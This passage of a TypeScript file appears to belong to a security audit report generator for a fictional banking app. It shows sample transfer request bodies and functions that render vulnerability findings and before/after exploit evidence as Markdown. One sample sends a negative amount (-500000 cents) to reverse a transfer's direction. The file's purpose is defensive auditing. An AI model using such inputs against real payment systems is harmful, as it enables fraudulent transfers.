            2,
          ),
        },
        {
          label: 'Negative Transfer Amount Edge Case',
          description: 'Tests negative amountCents (-500000) to invert transfer direction.',
          value: JSON.stringify(
            {
              amountCents: -500000,
              destinationAccount: 'ACCT-9001',
              simulateApprovalTimeout: false,
            },
            null,
            2,
          ),
        },
        {
          label: 'Valid Positive Transfer',
          description: 'Legitimate $450.00 transfer with healthy approval dependency.',
          value: JSON.stringify(
            {
              amountCents: 45000,
              destinationAccount: 'ACCT-9001',
              simulateApprovalTimeout: false,
            },
            null,
            2,
          ),
        },
      ],
    },
  },
];

export function generateVulnerabilityMarkdown(v: VulnerabilityFinding): string {
  return `# ${v.id}: ${v.title}

- **Severity:** ${v.severity} (CVSS ${v.cvssScore})
- **CVSS Vector:** \`${v.cvssVector}\`
- **Category:** ${v.owasp} (${v.cwe})
- **Endpoint:** \`${v.method} ${v.endpoint}\`
- **Status:** ${v.status}

---

## 1. What Was Broken

${v.whatWasBroken.overview}

**Root Cause:** ${v.whatWasBroken.rootCause}

**Affected File:** \`${v.whatWasBroken.filePath}\`

\`\`\`typescript
${v.whatWasBroken.vulnerableCode}
\`\`\`

---

## 2. Why It Mattered

${v.whyItMattered.impactSummary}

**Attack Scenario:** ${v.whyItMattered.attackScenario}

**Business & Security Risk:**
${v.whyItMattered.businessRisk.map((item) => `- ${item}`).join('\n')}

---

## 3. What Was Changed

${v.whatWasChanged.overview}

**Key Controls Implemented:**
${v.whatWasChanged.controlsAdded.map((item) => `- ${item}`).join('\n')}

**Remediated File:** \`${v.whatWasChanged.filePath}\`

\`\`\`typescript
${v.whatWasChanged.remediatedCode}
\`\`\`

---

## 4. Before / After Evidence

### Before Remediation (Exploitable)

> ${v.evidence.beforeAnnotation}

**Request:**
\`\`\`http
${v.evidence.beforeRequest}
\`\`\`

**Response:**
\`\`\`http
${v.evidence.beforeResponse}
\`\`\`

### After Remediation (Verified Blocked)

> ${v.evidence.afterAnnotation}

**Request:**
\`\`\`http
${v.evidence.afterRequest}
\`\`\`

**Response:**
\`\`\`http
${v.evidence.afterResponse}
\`\`\`
`;
}

export function generateFullAuditBundleMarkdown(): string {
  const header = `# Vanguard Ledger — Full Web Application Security Audit Report

- **Target Application:** ${AUDIT_METADATA.targetApp} (${AUDIT_METADATA.targetVersion})
- **Audit Date:** ${AUDIT_METADATA.auditDate}
- **Technology Stack:** ${AUDIT_METADATA.stack}
- **Total Findings:** ${VULNERABILITY_FINDINGS.length} (${VULNERABILITY_FINDINGS.filter((v) => v.severity === 'Critical').length} Critical, ${VULNERABILITY_FINDINGS.filter((v) => v.severity === 'High').length} High, ${VULNERABILITY_FINDINGS.filter((v) => v.severity === 'Medium').length} Medium)
- **Remediation Rate:** 100% (6 / 6 verified remediated)

## Executive Findings Matrix

| ID | Vulnerability | Severity | CVSS | OWASP Category | Status |
| :--- | :--- | :--- | :---: | :--- | :--- |
${VULNERABILITY_FINDINGS.map(
  (v) => `| ${v.id} | ${v.title} | ${v.severity} | ${v.cvssScore} | ${v.owasp} | ${v.status} |`,
).join('\n')}

---

`;

  return header + VULNERABILITY_FINDINGS.map(generateVulnerabilityMarkdown).join('\n\n---\n\n');
}
